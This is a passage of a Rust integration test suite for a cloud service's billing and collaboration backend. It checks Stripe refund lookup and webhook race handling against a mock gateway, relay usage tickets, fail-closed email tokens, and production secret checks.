                                    "payment_intent": "pi_legacy_recovered_99"
                                }));
                            }
                            (
                                StatusCode::OK,
                                Json(serde_json::json!({
                                    "has_more": false,
                                    "data": page2
                                })),
                            )
                        } else {
                            (
                                StatusCode::OK,
                                Json(serde_json::json!({ "has_more": false, "data": [] })),
                            )
                        }
                    }
                })
                .post(|| async {
                    Json(serde_json::json!({
                        "id": "cs_new_r15",
                        "url": "https://checkout.stripe.com/pay/cs_new_r15"
                    }))
                }),
            )
            .route(
                "/v1/checkout/sessions/{cs_id}",
                axum_get(|AxumPath(cs_id): AxumPath<String>| async move {
                    if cs_id == "cs_legacy_direct" {
                        (
                            StatusCode::OK,
                            Json(serde_json::json!({
                                "id": cs_id,
                                "payment_intent": "pi_from_cs_lookup"
                            })),
                        )
                    } else {
                        (StatusCode::NOT_FOUND, Json(serde_json::json!({})))
                    }
                }),
            )
            .route(
                "/v1/refunds",
                axum_post(move |body: String| {
                    let hits = refund_hits_ref.clone();
                    let cap = cap_ref.clone();
                    async move {
                        hits.fetch_add(1, Ordering::SeqCst);
                        cap.lock().unwrap().push(body);
                        Json(serde_json::json!({
                            "id": "re_r15_ok",
                            "status": "succeeded"
                        }))
                    }
                }),
            );

        let gw_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let gw_addr = gw_listener.local_addr().unwrap();
        let gw_srv = tokio::spawn(async move {
            let _ = axum::serve(gw_listener, mock_stripe).await;
        });

        let dir = TempDir::new("r15-stripe-lookup");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_stripe_config(
            Some("sk_test_r15".into()),
            Some(format!("http://{gw_addr}")),
        );
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, tok) = register_and_pay(&client, &base, "legacy@r15.test", false).await;

        // Case A: Legacy order with provider_trade_no = NULL & NOT matched -> NEVER falls back to another customer's session, NEVER calls /v1/refunds!
        let chk_missing: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord_missing = chk_missing["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord_missing, None).await;

        let bad_ref = client
            .post(format!("{base}/v1/admin/orders/{ord_missing}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(bad_ref.status(), StatusCode::BAD_GATEWAY);
        let bad_json: serde_json::Value = bad_ref.json().await.unwrap();
        assert!(bad_json["error"].as_str().unwrap().contains("payment_intent"));
        assert!(!saw_invalid_client_ref_param.load(Ordering::SeqCst));
        assert_eq!(
            refund_hits.load(Ordering::SeqCst),
            0,
            "POST /v1/refunds must NEVER be called without exact matching payment_intent/charge"
        );

        // Case B: Legacy order resolved on page 2 of paginated GET /v1/checkout/sessions (skipping unrelated customer sessions)
        *recoverable_session_order_id.lock().unwrap() = ord_missing.clone();
        let ok_rec = client
            .post(format!("{base}/v1/admin/orders/{ord_missing}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(ok_rec.status(), StatusCode::OK);
        assert!(!saw_invalid_client_ref_param.load(Ordering::SeqCst));
        assert_eq!(refund_hits.load(Ordering::SeqCst), 1);
        assert!(
            captured_refund_bodies.lock().unwrap()[0]
                .contains("payment_intent=pi_legacy_recovered_99")
        );

        // Case C: Legacy order resolved strictly via GET /v1/payment_intents/search (skipping non-matching PI)
        let chk_search: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord_search = chk_search["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord_search, None).await;
        *recoverable_search_order_id.lock().unwrap() = ord_search.clone();
        let ok_search = client
            .post(format!("{base}/v1/admin/orders/{ord_search}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(ok_search.status(), StatusCode::OK);
        assert_eq!(refund_hits.load(Ordering::SeqCst), 2);
        assert!(
            captured_refund_bodies.lock().unwrap()[1]
                .contains("payment_intent=pi_from_pi_search_77")
        );

        // Case D: Order storing checkout session ID (`cs_legacy_direct`) resolves payment_intent via GET /v1/checkout/sessions/{cs}
        let chk_cs: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord_cs = chk_cs["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord_cs, Some("cs_legacy_direct")).await;
        let ok_cs = client
            .post(format!("{base}/v1/admin/orders/{ord_cs}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(ok_cs.status(), StatusCode::OK);
        assert_eq!(refund_hits.load(Ordering::SeqCst), 3);
        assert!(
            captured_refund_bodies.lock().unwrap()[2].contains("payment_intent=pi_from_cs_lookup")
        );
        assert!(!saw_invalid_client_ref_param.load(Ordering::SeqCst));

        handle.abort();
        gw_srv.abort();
    }

    #[tokio::test]
    async fn r16_s03_concurrent_webhook_terminal_refund_guards_prevent_regression() {
        use axum::routing::post as axum_post;
        use std::sync::atomic::{AtomicU8, Ordering};
        use std::sync::Mutex;

        // 1 = fire concurrent succeeded webhook then return Pending (R-16)
        // 2 = fire concurrent succeeded webhook then return 500 Failed (S-03)
        let race_mode = Arc::new(AtomicU8::new(1));
        let race_mode_ref = race_mode.clone();
        let cloud_base_holder: Arc<Mutex<String>> = Arc::new(Mutex::new(String::new()));
        let cloud_base_ref = cloud_base_holder.clone();

        let mock_stripe = Router::new()
            .route(
                "/v1/checkout/sessions",
                axum_post(|| async {
                    Json(serde_json::json!({
                        "id": "cs_r16",
                        "url": "https://checkout.stripe.com/pay/cs_r16"
                    }))
                }),
            )
            .route(
                "/v1/refunds",
                axum_post(move |body: String| {
                    let mode = race_mode_ref.load(Ordering::SeqCst);
                    let cb_holder = cloud_base_ref.clone();
                    async move {
                        let params = parse_form_urlencoded(&body);
                        let pi = params
                            .get("payment_intent")
                            .cloned()
                            .unwrap_or_default();
                        let cloud_base = cb_holder.lock().unwrap().clone();
                        let wh_client = reqwest::Client::builder().no_proxy().build().unwrap();
                        let now_ts = Utc::now().timestamp();
                        let wh_body = serde_json::to_vec(&serde_json::json!({
                            "id": format!("evt_race_{mode}"),
                            "type": "refund.updated",
                            "data": {
                                "object": {
                                    "id": format!("re_race_win_{mode}"),
                                    "status": "succeeded",
                                    "payment_intent": pi
                                }
                            }
                        }))
                        .unwrap();
                        let r = wh_client
                            .post(format!("{cloud_base}/v1/billing/webhook/stripe"))
                            .header(
                                "Stripe-Signature",
                                stripe_sign_header("bill_sec", now_ts, &wh_body),
                            )
                            .header("Content-Type", "application/json")
                            .body(wh_body)
                            .send()
                            .await
                            .unwrap();
                        assert!(r.status().is_success());

                        if mode == 1 {
                            // R-16: Late Pending response AFTER webhook finalized `refunded`
                            (
                                StatusCode::OK,
                                Json(serde_json::json!({
                                    "id": "re_race_late_pending",
                                    "status": "pending"
                                })),
                            )
                        } else {
                            // S-03: Late 500 Failed response AFTER webhook finalized `refunded`
                            (
                                StatusCode::INTERNAL_SERVER_ERROR,
                                Json(serde_json::json!({ "error": { "message": "late timeout" } })),
                            )
                        }
                    }
                }),
            );

        let gw_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let gw_addr = gw_listener.local_addr().unwrap();
        let gw_srv = tokio::spawn(async move {
            let _ = axum::serve(gw_listener, mock_stripe).await;
        });

        let dir = TempDir::new("r16-s03-race");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_stripe_config(
            Some("sk_test_r16".into()),
            Some(format!("http://{gw_addr}")),
        );
        let (base, handle) = spawn_cloud_with_state(state).await;
        *cloud_base_holder.lock().unwrap() = base.clone();
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        // Case 1 (R-16): Late Pending MUST NOT regress `refunded` -> `refund_pending`
        let (_u1, tok1) = register_and_pay(&client, &base, "race1@r16.test", false).await;
        let chk1: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok1)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord1 = chk1["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord1, Some("pi_r16_case1")).await;

        let r1 = client
            .post(format!("{base}/v1/admin/orders/{ord1}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(r1.status(), StatusCode::OK);
        let r1_json: serde_json::Value = r1.json().await.unwrap();
        assert_eq!(r1_json["status"], "refunded");
        assert_eq!(r1_json["refund_channel_status"], "succeeded");

        let rcpt1: serde_json::Value = client
            .get(format!("{base}/v1/billing/orders/{ord1}/receipt"))
            .bearer_auth(&tok1)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(rcpt1["status"], "refunded");
        assert_eq!(rcpt1["refund_channel_status"], "succeeded");

        // Case 2 (S-03): Late Failed MUST NOT overwrite `refunded` / `succeeded` -> `failed`
        race_mode.store(2, Ordering::SeqCst);
        let (_u2, tok2) = register_and_pay(&client, &base, "race2@r16.test", false).await;
        let chk2: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok2)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord2 = chk2["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord2, Some("pi_r16_case2")).await;

        let r2 = client
            .post(format!("{base}/v1/admin/orders/{ord2}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(r2.status(), StatusCode::OK);
        let r2_json: serde_json::Value = r2.json().await.unwrap();
        assert_eq!(r2_json["status"], "refunded");
        assert_eq!(r2_json["refund_channel_status"], "succeeded");

        let rcpt2: serde_json::Value = client
            .get(format!("{base}/v1/billing/orders/{ord2}/receipt"))
            .bearer_auth(&tok2)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(rcpt2["status"], "refunded");
        assert_eq!(rcpt2["refund_channel_status"], "succeeded");

        handle.abort();
        gw_srv.abort();
    }

    #[tokio::test]
    async fn r02_r04_r09_collab_manifest_key_epoch_ticket_used_bytes_and_usage_balances() {
        let (_dir, _state, base, handle) = spawn_cloud("r02-r04-r09").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (u1, tok1) = register_and_pay(&client, &base, "own@collab.test", true).await;
        let (u2, tok2) = register_and_pay(&client, &base, "col@collab.test", true).await;

        let sp: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects"))
            .bearer_auth(&tok1)
            .json(&serde_json::json!({ "name": "Epoch & Manifest Repo" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(sp["key_epoch"], 1);
        let sp_id = sp["shared_project_id"].as_str().unwrap().to_string();

        assert_eq!(
            invite_and_accept_member(&client, &base, &sp_id, &tok1, "col@collab.test", &tok2)
                .await,
            StatusCode::OK
        );

        let pk1 = B64.encode(b"owner_ed25519_pubkey_32bytes_001");
        let manifest1 = "b3_abcdef0123456789_manifest_v1";

        let rdv: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/rendezvous"))
            .bearer_auth(&tok1)
            .json(&serde_json::json!({
                "node_id": "node_owner_1",
                "direct_addrs": ["127.0.0.1:9100"],
                "public_key_b64": pk1,
                "workspace_manifest_blake3": manifest1
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(rdv["key_epoch"], 1);
        let p1 = rdv["peers"]
            .as_array()
            .unwrap()
            .iter()
            .find(|p| p["user_id"] == u1)
            .unwrap();
        assert_eq!(p1["public_key_b64"], pk1);
        assert_eq!(p1["workspace_manifest_blake3"], manifest1);

        // GET /members also returns key_epoch, public_key_b64, and workspace_manifest_blake3
        let mems: serde_json::Value = client
            .get(format!("{base}/v1/shared-projects/{sp_id}/members"))
            .bearer_auth(&tok2)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(mems["key_epoch"], 1);
        let m1 = mems["members"]
            .as_array()
            .unwrap()
            .iter()
            .find(|m| m["user_id"] == u1)
            .unwrap();
        assert_eq!(m1["public_key_b64"], pk1);
        assert_eq!(m1["workspace_manifest_blake3"], manifest1);

        // R-04: Removing a member increments key_epoch and signals key_rotation_required=true!
        let rem: serde_json::Value = client
            .delete(format!("{base}/v1/shared-projects/{sp_id}/members/{u2}"))
            .bearer_auth(&tok1)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(rem["key_rotation_required"], true);
        assert_eq!(rem["key_epoch"], 2);

        let mems_after: serde_json::Value = client
            .get(format!("{base}/v1/shared-projects/{sp_id}/members"))
            .bearer_auth(&tok1)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(mems_after["key_epoch"], 2);

        // R-09: Relay usage ingest returns authoritative `user_balances` map!
        let usage_body = serde_json::to_vec(&serde_json::json!({
            "reports": [{
                "event_id": "ev_r09_bal_1",
                "user_id": u1,
                "shared_project_id": sp_id,
                "bytes": 4096
            }]
        }))
        .unwrap();
        let usage_sig = sign_hmac_b64("internal_sec", &usage_body);
        let usage_resp: serde_json::Value = client
            .post(format!("{base}/v1/internal/relay/usage"))
            .header("X-Relay-Signature", usage_sig)
            .header("Content-Type", "application/json")
            .body(usage_body)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(usage_resp["ok"], true);
        assert_eq!(usage_resp["applied"], 1);
        assert_eq!(usage_resp["user_balances"][&u1]["total_used_bytes"], 4096);
        assert_eq!(
            usage_resp["user_balances"][&u1]["remaining_bytes"],
            (db::ONE_TB_BYTES - 4096) as u64
        );

        // R-09: RelayTicket populates signed `issued_used_bytes` matching authoritative total_used_bytes!
        let tkt_resp: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/relay-ticket"))
            .bearer_auth(&tok1)
            .json(&serde_json::json!({ "node_id": "node_owner_1" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ticket: RelayTicket = serde_json::from_value(tkt_resp["ticket"].clone()).unwrap();
        assert_eq!(ticket.issued_used_bytes, 4096);
        assert_eq!(ticket.remaining_bytes, (db::ONE_TB_BYTES - 4096) as u64);
        let pub_b64 = tkt_resp["relay_pub_b64"].as_str().unwrap();
        let pub_bytes = B64.decode(pub_b64.as_bytes()).unwrap();
        let sig_bytes = B64.decode(ticket.signature_b64.as_bytes()).unwrap();
        ring::signature::UnparsedPublicKey::new(&ring::signature::ED25519, &pub_bytes)
            .verify(ticket.canonical_signing_message().as_bytes(), &sig_bytes)
            .expect("RelayTicket Ed25519 signature over canonical message with issued_used_bytes must verify");

        handle.abort();
    }

    #[tokio::test]
    async fn p0_1_dev_tokens_default_false_and_fail_closed_503_without_mail() {
        let dir = TempDir::new("p0-1-no-dev-tokens");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap();

        assert!(
            !state.should_expose_dev_tokens(),
            "CloudState::new must default expose_dev_tokens to false"
        );
        assert!(!state.has_mail_delivery());

        let state_check = state.clone();
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, tok) = register_and_pay(&client, &base, "nomail@p01.test", false).await;

        let ev_resp = client
            .post(format!("{base}/v1/auth/request-email-verify"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap();
        assert_eq!(ev_resp.status(), StatusCode::SERVICE_UNAVAILABLE);
        let ev_json: serde_json::Value = ev_resp.json().await.unwrap();
        assert_eq!(ev_json["code"], "SERVICE_UNAVAILABLE");
        assert!(ev_json.get("verify_token").is_none());

        let pr_resp = client
            .post(format!("{base}/v1/auth/password-reset/request"))
            .json(&serde_json::json!({ "email": "nomail@p01.test" }))
            .send()
            .await
            .unwrap();
        assert_eq!(pr_resp.status(), StatusCode::SERVICE_UNAVAILABLE);
        let pr_json: serde_json::Value = pr_resp.json().await.unwrap();
        assert_eq!(pr_json["code"], "SERVICE_UNAVAILABLE");
        assert!(pr_json.get("reset_token").is_none());

        // Zero token rows should have been persisted when mail delivery is unconfigured
        {
            let conn = state_check.db.conn.lock().unwrap();
            let ev_cnt: i64 = conn
                .query_row("SELECT COUNT(*) FROM email_verifications", [], |r| r.get(0))
                .unwrap();
            let pr_cnt: i64 = conn
                .query_row("SELECT COUNT(*) FROM password_resets", [], |r| r.get(0))
                .unwrap();
            assert_eq!(ev_cnt, 0);
            assert_eq!(pr_cnt, 0);
        }

        handle.abort();
    }

    #[tokio::test]
    async fn p0_2_p0_3_empty_secret_guard_prod_self_check_and_unconfigured_live_checkout_502() {
        // 1. Empty HMAC secret MUST always fail verification
        let empty_sig = sign_hmac_b64("", b"payload");
        assert!(!verify_hmac_b64("", b"payload", &empty_sig));
        assert!(!verify_hmac_b64("   ", b"payload", &empty_sig));

        // 2. Empty admin_secret MUST reject empty X-Admin-Secret with 401
        let empty_dir = TempDir::new("p0-2-empty-admin");
        let empty_db = CloudDb::open(&empty_dir.0.join("cloud.sqlite")).unwrap();
        let empty_state = CloudState::new(
            empty_db,
            empty_dir.0.join("storage"),
            "strong_billing_secret_123456".into(),
            "strong_internal_secret_123456".into(),
            "strong_cdn_secret_123456".into(),
            "".into(),
        )
        .unwrap();
        let (empty_base, empty_handle) = spawn_cloud_with_state(empty_state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let bypass_try = client
            .get(format!("{empty_base}/v1/admin/overview"))
            .header("X-Admin-Secret", "")
            .send()
            .await
            .unwrap();
        assert_eq!(bypass_try.status(), StatusCode::UNAUTHORIZED);
        let bypass_missing = client
            .get(format!("{empty_base}/v1/admin/overview"))
            .send()
            .await
            .unwrap();
        assert_eq!(bypass_missing.status(), StatusCode::UNAUTHORIZED);
        empty_handle.abort();

        // 3. Production readiness self-check rejects weak/default secrets & unsafe flags
        let prod_dir = TempDir::new("p0-2-prod-check");
        let prod_db = CloudDb::open(&prod_dir.0.join("cloud.sqlite")).unwrap();
        let weak_state = CloudState::new(
            prod_db,
            prod_dir.0.join("storage"),
            "dev-billing-hmac-secret".into(),
            "strong_internal_secret_123456".into(),
            "strong_cdn_secret_123456".into(),
            "strong_admin_secret_123456".into(),
        )
        .unwrap();
        assert!(weak_state
            .validate_production_readiness_with_flags("127.0.0.1:8787", None, false)
            .is_ok());
        assert!(weak_state
            .validate_production_readiness_with_flags("0.0.0.0:8787", None, true)
            .is_ok());
        assert!(weak_state
            .validate_production_readiness_with_flags("0.0.0.0:8787", None, false)
            .is_err());
        assert!(weak_state
            .validate_production_readiness_with_flags("127.0.0.1:8787", Some("production"), false)
            .is_err());

        let strong_db = CloudDb::open(&prod_dir.0.join("strong.sqlite")).unwrap();
        let strong_state_missing_grant = CloudState::new(
            strong_db,
            prod_dir.0.join("strong-storage"),
            "strong_billing_secret_123456".into(),
            "strong_internal_secret_123456".into(),
            "strong_cdn_secret_123456".into(),
            "strong_admin_secret_123456".into(),
        )
        .unwrap();
        // K03: Default dev grant webhook secret and secret reusing billing_hmac_secret MUST fail in prod
        assert!(strong_state_missing_grant
            .validate_production_readiness_with_flags("0.0.0.0:8787", Some("production"), false)
            .is_err());
        assert!(strong_state_missing_grant
            .clone()
            .with_grant_hmac_secret("strong_billing_secret_123456".into())
            .validate_production_readiness_with_flags("0.0.0.0:8787", Some("production"), false)
            .is_err());
        let strong_state = strong_state_missing_grant
            .with_grant_hmac_secret("strong_grant_secret_123456".into());
        // PUB-06: strong HMAC secrets alone are not enough — TEMPLATE + REGISTRY keys required.
        assert!(strong_state
            .validate_production_readiness_with_flags("0.0.0.0:8787", Some("production"), false)
            .is_err());
        let strong_ready = strong_state.clone().with_signing_keys_marked_from_env();
        assert!(strong_ready
            .validate_production_readiness_with_flags("0.0.0.0:8787", Some("production"), false)
            .is_ok());
        assert!(strong_ready
            .clone()
            .with_expose_dev_tokens(true)
            .validate_production_readiness_with_flags("0.0.0.0:8787", Some("production"), false)
            .is_err());
        assert!(strong_ready
            .clone()
            .with_allow_mock_checkout_fallback(true)
            .validate_production_readiness_with_flags("0.0.0.0:8787", Some("production"), false)
            .is_err());

        // 4. Default CloudState::new rejects unconfigured live stripe/alipay/wechat_pay checkout with 502 while sandbox succeeds!
        let state_check = strong_state.clone();
        let (base, handle) = spawn_cloud_with_state(strong_state).await;
        let (_uid, tok) = register_and_pay(&client, &base, "livechk@p03.test", false).await;

        for provider in ["stripe", "alipay", "wechat_pay"] {
            assert!(!payment_providers::has_outbound_checkout_gateway(
                &state_check,
                provider
            ));
            let resp = client
                .post(format!("{base}/v1/billing/checkout"))
                .bearer_auth(&tok)
                .json(&serde_json::json!({
                    "sku": "membership_annual_15usd",
                    "provider": provider
                }))
                .send()
                .await
                .unwrap();
            assert_eq!(
                resp.status(),
                StatusCode::BAD_GATEWAY,
                "unconfigured live provider `{provider}` must fail closed with 502"
            );
            let body: serde_json::Value = resp.json().await.unwrap();
            assert_eq!(body["code"], "BAD_GATEWAY");
            assert!(body.get("checkout_url").is_none());
        }

        assert!(payment_providers::has_outbound_checkout_gateway(
            &state_check,
            "sandbox"
        ));
        let sb_resp = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "sku": "membership_annual_15usd",
                "provider": "sandbox"
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(sb_resp.status(), StatusCode::OK);
        let sb_json: serde_json::Value = sb_resp.json().await.unwrap();
        assert_eq!(sb_json["provider"], "sandbox");
        assert!(sb_json["checkout_url"].is_string());

        handle.abort();
    }

    #[tokio::test]
    async fn r11_stripe_mixed_charge_refunded_and_refund_updated_no_double_counting_both_orders() {
        let (_dir, _state, base, handle) = spawn_cloud("r11-stripe-mixed").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let now_ts = Utc::now().timestamp();

        // Ordering A: charge.refunded(800, no refunds.data amounts) -> refund.updated(re_mix_a1, 800) -> refund.updated(re_mix_a2, 700)
        let (_ua, tok_a) = register_and_pay(&client, &base, "mix_a@r11.test", false).await;
        let chk_a: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok_a)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord_a = chk_a["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord_a, Some("pi_mix_a")).await;

        let ch_a = serde_json::to_vec(&serde_json::json!({
            "id": "evt_mix_ch_a1",
            "type": "charge.refunded",
            "data": {
                "object": {
                    "id": "ch_mix_a",
                    "payment_intent": "pi_mix_a",
                    "amount": 1500,
                    "amount_refunded": 800,
                    "refunded": false
                }
            }
        }))
        .unwrap();
        let r_ch_a: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &ch_a))
            .header("Content-Type", "application/json")
            .body(ch_a)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(r_ch_a["action"], "partially_refunded");

        let ref_a1 = serde_json::to_vec(&serde_json::json!({
            "id": "evt_mix_ref_a1",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_mix_a1",
                    "status": "succeeded",
                    "amount": 800,
                    "payment_intent": "pi_mix_a"
                }
            }
        }))
        .unwrap();
        let r_ref_a1: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header(
                "Stripe-Signature",
                stripe_sign_header("bill_sec", now_ts, &ref_a1),
            )
            .header("Content-Type", "application/json")
            .body(ref_a1)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(r_ref_a1["action"], "partially_refunded");

        let rcpt_a_mid: serde_json::Value = client
            .get(format!("{base}/v1/billing/orders/{ord_a}/receipt"))
            .bearer_auth(&tok_a)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(rcpt_a_mid["status"], "paid");
        assert_eq!(rcpt_a_mid["refunded_amount_cents"], 800);

        let me_a_mid: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok_a)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_a_mid["is_paid_member"], true);

        let ref_a2 = serde_json::to_vec(&serde_json::json!({
            "id": "evt_mix_ref_a2",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_mix_a2",
                    "status": "succeeded",
                    "amount": 700,
                    "payment_intent": "pi_mix_a"
                }
            }
        }))
        .unwrap();
        let r_ref_a2: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header(
                "Stripe-Signature",
                stripe_sign_header("bill_sec", now_ts, &ref_a2),
            )
            .header("Content-Type", "application/json")
            .body(ref_a2)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(r_ref_a2["action"], "refunded");

        let me_a_done: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok_a)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_a_done["is_paid_member"], false);

        // Ordering B (reverse): refund.updated(re_mix_b1, 800) -> charge.refunded(800 with refunds.data) -> refund.updated(re_mix_b2, 700)
        let (_ub, tok_b) = register_and_pay(&client, &base, "mix_b@r11.test", false).await;
        let chk_b: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok_b)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord_b = chk_b["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord_b, Some("pi_mix_b")).await;

        let ref_b1 = serde_json::to_vec(&serde_json::json!({
            "id": "evt_mix_ref_b1",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_mix_b1",
                    "status": "succeeded",
                    "amount": 800,
                    "payment_intent": "pi_mix_b"
                }
            }
        }))
        .unwrap();
        let r_ref_b1: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header(
                "Stripe-Signature",
                stripe_sign_header("bill_sec", now_ts, &ref_b1),
            )
            .header("Content-Type", "application/json")
            .body(ref_b1)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(r_ref_b1["action"], "partially_refunded");

        let ch_b = serde_json::to_vec(&serde_json::json!({
            "id": "evt_mix_ch_b1",
            "type": "charge.refunded",
            "data": {
                "object": {
                    "id": "ch_mix_b",
                    "payment_intent": "pi_mix_b",
                    "amount": 1500,
                    "amount_refunded": 800,
                    "refunded": false,
                    "refunds": {
                        "data": [{ "id": "re_mix_b1", "amount": 800, "status": "succeeded" }]
                    }
                }
            }
        }))
        .unwrap();
        let r_ch_b: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &ch_b))
            .header("Content-Type", "application/json")
            .body(ch_b)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(r_ch_b["action"], "partially_refunded");

        let me_b_mid: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok_b)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_b_mid["is_paid_member"], true);

        let ref_b2 = serde_json::to_vec(&serde_json::json!({
            "id": "evt_mix_ref_b2",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_mix_b2",
                    "status": "succeeded",
                    "amount": 700,
                    "payment_intent": "pi_mix_b"
                }
            }
        }))
        .unwrap();
        let r_ref_b2: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header(
                "Stripe-Signature",
                stripe_sign_header("bill_sec", now_ts, &ref_b2),
            )
            .header("Content-Type", "application/json")
            .body(ref_b2)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(r_ref_b2["action"], "refunded");

        let me_b_done: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok_b)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_b_done["is_paid_member"], false);

        handle.abort();
    }

    #[tokio::test]
    async fn r10_r13_legacy_order_refund_revokes_unlinked_grants_and_repairs_cny_currency_and_receipts()
    {
